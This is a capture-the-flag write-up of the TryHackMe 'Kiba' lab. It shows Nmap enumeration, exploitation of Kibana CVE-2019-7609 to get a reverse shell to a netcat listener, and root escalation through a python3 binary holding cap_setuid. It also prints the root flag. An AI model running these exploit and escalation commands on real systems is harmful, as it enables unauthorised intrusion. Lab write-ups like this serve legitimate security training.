# TryHackMe - Kiba Write-up

Detailed write-up of the **Kiba** machine from TryHackMe.

---

# Reconnaissance

Initially, I performed a basic scan using standard Nmap scripts to identify services and versions running on the target:

```bash
nmap 10.XX.XXX.XX -sS -sC -sV
```

### Result

```bash
22/tcp open  ssh   OpenSSH 7.2p2 Ubuntu
80/tcp open  http  Apache httpd 2.4.18
```

## Initial Analysis

- **Port 22:** SSH service available.
- **Port 80:** Apache web server running.

At first glance, the target appeared to have a relatively small attack surface, exposing only SSH and a web application.

However, quick scans may miss services running on uncommon ports. For this reason, a more comprehensive enumeration was performed:

```bash
nmap -p- 10.XX.XXX.XX -T4
```

### Result

```bash
22/tcp   open  ssh       OpenSSH 7.2p2 Ubuntu
80/tcp   open  http      Apache httpd 2.4.18
5044/tcp open  lxi-evntsvc?
5601/tcp open  http      Elasticsearch Kibana
```

## Analysis

The discovery of port **5601** completely changed the focus of the investigation.

Initially, the analysis was concentrated on the Apache server running on port 80. However, applications such as Kibana often contain known vulnerabilities associated with specific versions.

---

# Kibana Enumeration

Through the Kibana web interface, by accessing the **Management** section, it was possible to identify the running version.

<img width="690" height="566" alt="Kibana Version" src="https://github.com/user-attachments/assets/d72e79c8-1476-4452-82c6-557404bfe66a"/>

After identifying the application version, I began researching known vulnerabilities related to it.

The vulnerability **CVE-2019-7609** was identified, a **Remote Code Execution (RCE)** flaw that allows remote command execution on vulnerable versions of Kibana.

The following project was used for exploitation:

```bash
git clone https://github.com/LandGrey/CVE-2019-7609.git

cd CVE-2019-7609
```

---

# Listener Setup

Before executing the exploit, it was necessary to configure a listener on the attacking machine to receive the reverse shell:

```bash
nc -lnvp 9999
```

Where:

- **9999** → port used to receive the reverse connection

---

# Exploitation

With the listener active, the exploit was executed:

```bash
python2 CVE-2019-7609-kibana-rce.py \
-u http://10.XX.XXX.XX:5601 \
-host 10.XXX.XXX.XX \
-port 9999 \
--shell
```

## Parameters Used

| Parameter | Description |
|------------|------------|
| `-u` | Target URL |
| `-host` | VPN interface IP (tun0) |
| `-port` | Port used by the listener |
| `--shell` | Requests a reverse shell |

### Result

```bash
[+] http://10.XX.XXX.XX:5601 maybe exists CVE-2019-7609 vulnerability

[+] reverse shell completely!
```

Returning to the listener:

```bash
connect to [10.XXX.XXX.XX]
from [10.XX.XXX.XX]
```

Initial access to the system was successfully obtained.

<img width="611" height="119" alt="Reverse Shell" src="https://github.com/user-attachments/assets/c1f2cf73-d771-490d-b5ed-01901b4e9b73"/>

---

# Post-Exploitation Enumeration

After obtaining initial access, a search was performed for the first flag:

```bash
find / -name user.txt 2>/dev/null
```

### Result

```bash
/home/kiba/user.txt
```

Reading the flag:

```bash
cat /home/kiba/user.txt
```

<img width="292" height="90" alt="User Flag" src="https://github.com/user-attachments/assets/12734a2d-2357-4474-86c0-fd1f3d62b430"/>

---

# Privilege Escalation

Initially, it was verified whether the current user had sudo privileges:

```bash
sudo -l
```

### Result

```bash
Sorry, user kiba may not run sudo
```

No sudo permissions were found.

As an alternative, an enumeration of Linux Capabilities present on the system was performed:

```bash
getcap -r / 2>/dev/null
```

### Result

```bash
/home/kiba/.hackmeplease/python3 = cap_setuid+ep
```

## Analysis

The capability:

```bash
cap_setuid+ep
```

allows changing the UID of the executed process.

Since the binary possessed the required capability to modify the UID, it was possible to use it to change the current UID to **0**, corresponding to the **root** user.

Exploitation:

```bash
./python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

### Result

```bash
root@kiba:/home/kiba#
```

Privileges were successfully escalated.

<img width="699" height="90" alt="Root Shell" src="https://github.com/user-attachments/assets/f7c09d61-1195-414c-b0bc-f29e1cd68d6a"/>

---

# Capturing the Root Flag

Searching for the flag:

```bash
find / -name root.txt 2>/dev/null
```

### Result

```bash
/root/root.txt
```

Reading the file:

```bash
cat /root/root.txt
```

Result:

```bash
THM{pr1v1lege_escalat1on_us1ng_capab1l1t1es}
```

---

# Conclusion

The compromise occurred due to the exposure of a vulnerable Kibana instance containing **CVE-2019-7609**, allowing remote command execution and initial system access.

Later, through local enumeration, a misconfiguration involving **Linux Capabilities** was identified, allowing privilege escalation to **root**.

This attack flow highlights the importance of:

- Keeping applications updated
- Restricting exposure of internal services
- Monitoring Linux capabilities
- Applying proper hardening in production environments

---
